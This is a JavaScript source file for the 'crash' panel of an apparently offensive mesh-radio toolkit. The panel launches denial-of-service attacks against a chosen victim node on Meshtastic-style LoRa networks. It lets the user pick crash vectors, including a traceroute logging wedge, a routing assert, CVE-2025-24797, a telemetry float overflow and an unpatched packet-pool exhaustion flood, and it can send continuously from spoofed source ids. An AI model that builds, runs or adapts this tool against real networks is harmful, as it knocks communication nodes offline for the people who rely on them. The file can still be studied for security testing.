// trkill (Crash) — web UI, co-located with its device code (trkill.h/.cpp).
// A tool exports a panel descriptor { id, label, view }; app.js registers it
// as a tab. Sends known crash-causing packets at a victim, one after another
// when several vectors are checked:
//  - traceroute: minimal traceroute request from an unknown source; on
//    vulnerable nodes (notably ESP32-C6) the %f reply logging wedges the CPU
//    -> interrupt watchdog reboot.
//  - routing: GHSA-4q84 want_response Routing packet; assert(0) in
//    allocReply() on firmware before dc100e4d3 (2025-03-16).
//  - union: CVE-2025-24797 decoded/encrypted union overflow; the victim's own
//    rebroadcast memcpy overflows radioBuffer (broadcast, fw < 2.6.2).
//  - telemetry: metrics at FLT_MAX overflow dtostrf's char[33] on the OLED
//    render path (nRF52/RP2040/STM32; upstream #10862, fixed only on 2.8-dev).

import { state, el, when } from "@nemanjan00/qrp";
import { api, parseKeyB64, parseNodeId } from "../../web/src/client.js";  // shared transport (HTTP or USB serial) + input parsers
import { nodePicker } from "../../web/src/nodepicker.js";  // searchable node-db typeahead
import { pref, hx, numFromHex } from "../../web/app.js";  // Simplified/Advanced mode + channel-hash 0xNN formatting (import cycle safe — render-time)


const tk = state({
  target: "",   // victim node id (hex) — must be a real node
  from: "",     // spoofed source (empty = fresh random unknown id per packet)
  interval: 500,
  count: 0,     // 0 = continuous
  channel: 8,
  key: "AQ==",
  vecTraceroute: true,   // crash vectors — several on = alternate per packet
  vecRouting: false,
  vecUnion: false,
  vecTelemetry: false,
  vecPool: false,
  running: false,
  status: "",
  sel: -1, // channel-picker selection, so a re-render can't snap back to "(custom)"
});

// Channel/key registry for the picker — fetched from the device (same store the
// Channels/Keys editors use), so picking a channel prefills its hash + key.
// Re-run on every tab activation (view) so Settings edits propagate.
const picker = state({ channels: [], keys: [], err: "" });
function loadPicker() {
  Promise.all([api.getChannels(), api.getKeys()])
    .then(([c, k]) => {
      picker.channels = c.channels || [];
      picker.keys = k.keys || [];
      picker.err = "";
    })
    .catch(() => { picker.err = "channel/key fetch failed"; });
}
loadPicker();
function pickChannel(idx) {
  tk.sel = idx;
  const c = picker.channels[idx];
  if (!c) { tk.status = ""; return; } // "(custom)"
  tk.channel = c.hash || 0;
  const key = picker.keys.find((k) => k.id === c.key_id);
  if (key && key.psk && key.psk.length) {
    tk.key = btoa(String.fromCharCode(...key.psk));
    tk.status = "";
  } else {
    tk.key = "AQ==";
    tk.status = "channel key missing — using default key"; // don't silently substitute
  }
}

async function start() {
  const target = parseNodeId(tk.target);
  if (target == null) { tk.status = "pick a victim (target node hex)"; return; }
  // from empty = random (intended); a non-empty typo must not silently spoof id 0.
  const from = parseNodeId(tk.from);
  if (tk.from && from == null) { tk.status = "from: not hex (leave blank for random)"; return; }
  let key;
  try { key = parseKeyB64(tk.key); } catch (e) { tk.status = e.message; return; }
  if (!window.confirm("Crash this node?\nWatchdog-reboots the target (esp. ESP32-C6) for as long as it runs. Only on a mesh you are authorized to test.")) return;
  tk.status = "";
  try {
    await api.traceCrash({
      target,
      from: from || 0,  // 0 => device picks a random unknown id
      channel: tk.channel | 0,
      key,
      count: Math.max(0, tk.count | 0),
      interval_ms: Math.max(20, tk.interval | 0),  // floor so a 0/typo can't hot-loop TX
      traceroute: !!tk.vecTraceroute,
      routing: !!tk.vecRouting,
      union_overflow: !!tk.vecUnion,
      telemetry_float: !!tk.vecTelemetry,
      pool_exhaust: !!tk.vecPool,
    });
    tk.running = true;
  } catch (e) { tk.status = "send failed: " + (e && e.message ? e.message : e); }
}

async function stop() {
  try {
    await api.traceCrash({ stop: true });
    tk.running = false; // only on success — a failed stop keeps the honest "running" state
  } catch (e) { tk.status = "stop failed: " + (e && e.message ? e.message : e); }
}

function view() {
  loadPicker(); // tab activation — pick up channel/key edits made in Settings
  return el("div", { class: "blast" }, [
    el("div", { class: "section-title" }, "CRASH"),
    el("p", { class: "dim" }, "DoS via known crash vectors — watchdog/assert-reboots the victim while running (pick vectors below)"),
    nodePicker(tk, "target", { label: "victim from node db", chanField: "channel", keyField: "key" }),
    el("div", { class: "blast-row" }, [
      el("span", { class: "keylbl" }, "target node hex"),
      el("input", { class: "blast-in", placeholder: "!1234abcd", spellcheck: "false", bind: [tk, "target"] }),
      el("span", { class: "keylbl" }, "from hex"),
      el("input", { class: "blast-in sm", placeholder: "random", bind: [tk, "from"] }),
    ]),
    // Optionally spoof the source as a real mesh node (empty = random unknown).
    nodePicker(tk, "from", { label: "spoof source from node db", chanField: "channel", keyField: "key" }),
    el("div", { class: "blast-row" }, [
      el("span", { class: "keylbl" }, "interval ms"),
      el("input", { class: "blast-in sm", bind: [tk, "interval"] }),
      el("span", { class: "keylbl" }, "count (0=continuous)"),
      el("input", { class: "blast-in sm", bind: [tk, "count"] }),
    ]),
    el("div", {}, () => el("div", { class: "blast-row" }, [
      el("span", { class: "keylbl" }, "channel"),
      el("select", { class: "blast-in", value: () => String(tk.sel), onchange: (e) => pickChannel(+e.target.value) }, [
        el("option", { value: "-1" }, "(custom)"),
        ...picker.channels.map((c, i) => el("option", { value: String(i) }, c.name || "(unnamed)")),
      ]),
      el("button", { class: "btn", onclick: loadPicker, title: "reload channels" }, "↻"),
      el("span", { class: "warn" }, () => picker.err),
    ])),
    // Advanced only: the channel dropdown above already prefills hash + key.
    when(() => pref.advanced, () => el("div", { class: "blast-row" }, [
      el("span", { class: "keylbl" }, "channel hash"),
      el("input", { class: "blast-in sm", spellcheck: "false", value: () => "0x" + hx(tk.channel & 0xff, 2),
        onchange: (e) => { const v = numFromHex(e.target.value); if (v !== null) tk.channel = v & 0xff; } }),
      el("span", { class: "keylbl" }, "key (base64)"),
      el("input", { class: "blast-in", bind: [tk, "key"] }),
    ])),
    el("div", { class: "section-title" }, "CRASH VECTORS (several on = alternate per packet)"),
    el("label", { class: "blast-row", title: "minimal traceroute request from an unknown source — %f reply logging wedges single-core nodes (confirmed ESP32-C6), v2.5.0+" }, [
      el("input", { type: "checkbox", bind: [tk, "vecTraceroute"] }),
      el("span", { class: "keylbl" }, "traceroute (%f wedge, C6)"),
    ]),
    el("label", { class: "blast-row", title: "GHSA-4q84 want_response Routing packet — assert(0) in allocReply() on firmware before 2025-03-16 (dc100e4d3)" }, [
      el("input", { type: "checkbox", bind: [tk, "vecRouting"] }),
      el("span", { class: "keylbl" }, "routing assert (fw < 2025-03-16)"),
    ]),
    el("label", { class: "blast-row", title: "CVE-2025-24797 union overflow — malformed Data corrupts encrypted.size; victim's own rebroadcast memcpy overflows radioBuffer. Broadcast, fw < 2.6.2" }, [
      el("input", { type: "checkbox", bind: [tk, "vecUnion"] }),
      el("span", { class: "keylbl" }, "union overflow (fw < 2.6.2, bcast)"),
    ]),
    el("label", { class: "blast-row", title: "telemetry metrics at FLT_MAX — screen renders via dtostrf into char[33] and overflows on nRF52/RP2040/STM32 (upstream #10862, fixed only on 2.8-dev). Broadcast; victim needs a screen showing telemetry" }, [
      el("input", { type: "checkbox", bind: [tk, "vecTelemetry"] }),
      el("span", { class: "keylbl" }, "telemetry float (nRF52 scr / C6 %f)"),
    ]),
    el("label", { class: "blast-row", title: "flood-assisted: DMs routed via next_hop=victim park retransmission entries until the static packet pool drains and an RX/relay/ack alloc derefs NULL (audit 2026-08, no upstream fix). nRF52/RP2040/ESP32-no-PSRAM, any version. Needs the target set; keep it running" }, [
      el("input", { type: "checkbox", bind: [tk, "vecPool"] }),
      el("span", { class: "keylbl" }, "pool exhaust (nRF52/RP2040, flood)"),
    ]),
    el("div", { class: "blast-row" }, [
      el("button", { class: () => "btn go" + (tk.running ? " on" : ""), onclick: start }, "start"),
      el("button", { class: "btn", onclick: stop }, "stop"),
      el("span", { class: () => "blast-stat" + (tk.running ? " on" : "") }, () => tk.status || (tk.running ? "● crashing" : "idle")),
    ]),
  ]);
}

export default { id: "trkill", label: "crash", view };
